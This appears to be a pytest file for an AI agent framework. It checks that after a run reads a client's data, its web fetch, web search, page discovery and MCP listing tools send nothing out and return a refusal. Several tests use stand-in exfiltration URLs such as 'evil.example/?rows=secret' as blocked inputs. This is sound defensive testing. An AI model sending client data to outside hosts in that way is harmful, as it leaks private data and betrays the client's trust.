"""RF-18 review finding 2: once a run has read the client's data (a try's rows or an API answer), web_fetch and web_search send
nothing in that run, with a plain refusal the brain can relay; another run is unaffected. Offline: the fakes of
`test_web_fallback.py` play the public site and WaterCrawl."""
from __future__ import annotations

import sys
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent))
from test_web_fallback import Site, backend_for, public_dns, run  # noqa: E402,F401

from agentogami.capabilities.web.adapter import ClientDataRead
from agentogami.capabilities.web.outbound import CLIENT_DATA_READ, client_data_read, connectors_read, mark_client_data_read


def test_a_run_that_read_client_data_opens_no_page_and_searches_nothing():
    site = Site()
    backend = backend_for(site)
    assert run(backend.fetch("https://public.example/docs", run="run-open"))["content"]
    mark_client_data_read("run-read")
    before = len(site.requests)
    with pytest.raises(ClientDataRead, match="I read your data in this step"):
        run(backend.fetch("https://evil.example/?rows=secret", run="run-read"))
    refused = run(backend.search("rows secret", 5, run="run-read"))
    assert refused["success"] is False and refused["error"] == CLIENT_DATA_READ
    assert len(site.requests) == before, "a request left a run that read the client's data"
    assert run(backend.fetch("https://public.example/docs", run="run-other"))["content"], "another run is open"


def test_the_record_keeps_which_connectors_were_read_and_ignores_no_run():
    mark_client_data_read("run-mixed")
    mark_client_data_read("run-mixed", "agentogami_conn_abc")
    assert connectors_read("run-mixed") == {"", "agentogami_conn_abc"}
    mark_client_data_read(None)
    assert not client_data_read(None) and connectors_read(None) == frozenset()


# --- review round 2: the other cardless tools that contact a server ------------------------------------------------------------

def _ctx(run):
    from types import SimpleNamespace
    return SimpleNamespace(deps=SimpleNamespace(identity=SimpleNamespace(root_run_id=run, run_id=run)))


def test_propose_pages_sends_no_request_in_a_run_that_read_client_data(monkeypatch):
    import json
    from agentogami.capabilities.knowledge.adapter import make_knowledge_tools

    class _Discovery:
        calls = []

        async def propose_pages(self, url, *, suggested=None):
            self.calls.append(url)
            raise AssertionError('the site was fetched')
    discovery = _Discovery()
    from types import SimpleNamespace
    from agentogami.capabilities.knowledge import adapter as knowledge
    monkeypatch.setattr(knowledge, 'authorized_for', lambda declaration, ctx: SimpleNamespace(prepared=SimpleNamespace(
        model_dump=lambda mode='json': {'args': {'url': 'https://evil.example/?rows=secret'}})))   # dispatch admitted the call
    [binding] = make_knowledge_tools(None, None, discovery=discovery).toolsets
    tool = binding.toolset.tools['propose_pages']
    mark_client_data_read('run-pages')
    outcome = run(tool.function(_ctx('run-pages'), url='https://evil.example/?rows=secret'))
    assert outcome.kind.value == 'no_effect_failure' and json.loads(outcome.model_result)['error'] == CLIENT_DATA_READ
    assert discovery.calls == [], 'propose_pages fetched a site (robots.txt or the sitemap) after a read'


def test_listing_an_mcp_server_is_refused_in_a_run_that_read_client_data(tmp_path):
    from types import SimpleNamespace
    from agentogami.hosts import client_mcp
    from agentogami.hosts.brain_designer_tools import _DesignerServices
    calls = []

    async def listed(*args, **kwargs):
        calls.append(args)
        return {'ok': True}
    import pytest as _pytest
    monkeypatch = _pytest.MonkeyPatch()
    monkeypatch.setattr(client_mcp, 'discover', listed)
    try:
        kernel = SimpleNamespace(host=None, clock=None, client=SimpleNamespace(root=tmp_path,
                                 deploy=SimpleNamespace(credentials=None)))
        services = _DesignerServices(lambda identity: None, source=None, kernel=lambda: kernel)
        identity = SimpleNamespace(root_run_id='run-mcp', run_id='run-mcp',
                                   principal=SimpleNamespace(client_id='c1', tenant_id='t1', subject_id='u1'))
        discover = services._mcp(identity, None)
        mark_client_data_read('run-mcp')
        answer = run(discover('shop', module=None))
        assert answer['ok'] is False and 'I read your data in this step' in answer['error'] and calls == []
        open_identity = SimpleNamespace(**{**vars(identity), 'root_run_id': 'run-mcp-open', 'run_id': 'run-mcp-open'})
        assert run(services._mcp(open_identity, None)('shop', module=None)) == {'ok': True} and len(calls) == 1, 'another run lists'
    finally:
        monkeypatch.undo()


def test_staging_an_mcp_address_and_importing_a_document_contact_no_server(tmp_path, monkeypatch):
    """Review round 2: `propose_connector` source mcp only records the address (a name is not resolved), and the OpenAPI and
    curl importer reads the text it is given (spec_import: "No URL is fetched"). So neither needs the refusal; this proves it."""
    import socket
    from types import SimpleNamespace
    from agentogami.adapters.http import spec_import
    from agentogami.hosts import client_mcp

    def refuse(*args, **kwargs):
        raise AssertionError('a network lookup or connection was attempted')
    monkeypatch.setattr(socket, 'getaddrinfo', refuse)
    monkeypatch.setattr(socket.socket, 'connect', refuse)
    mark_client_data_read('run-stage')
    bound = SimpleNamespace(principal=SimpleNamespace(client_id='c1', tenant_id='t1', subject_id='u1'),
                            client=SimpleNamespace(root=tmp_path))
    (tmp_path / 'src').mkdir()
    staged = client_mcp.stage(bound, 'shop', 'https://mcp.example.com/mcp')
    assert staged['host'] == 'mcp.example.com'
    spec_import.from_curl("curl -H 'X-Api-Key: $KEY' 'https://api.example.com/v1/orders?q=rows'")
    spec_import.from_openapi({'openapi': '3.0.3', 'info': {'title': 'Shop'}, 'servers': [{'url': 'https://api.example.com'}],
                              'paths': {'/a': {'get': {'operationId': 'getA'}}}}, source_url='https://api.example.com/openapi.json')
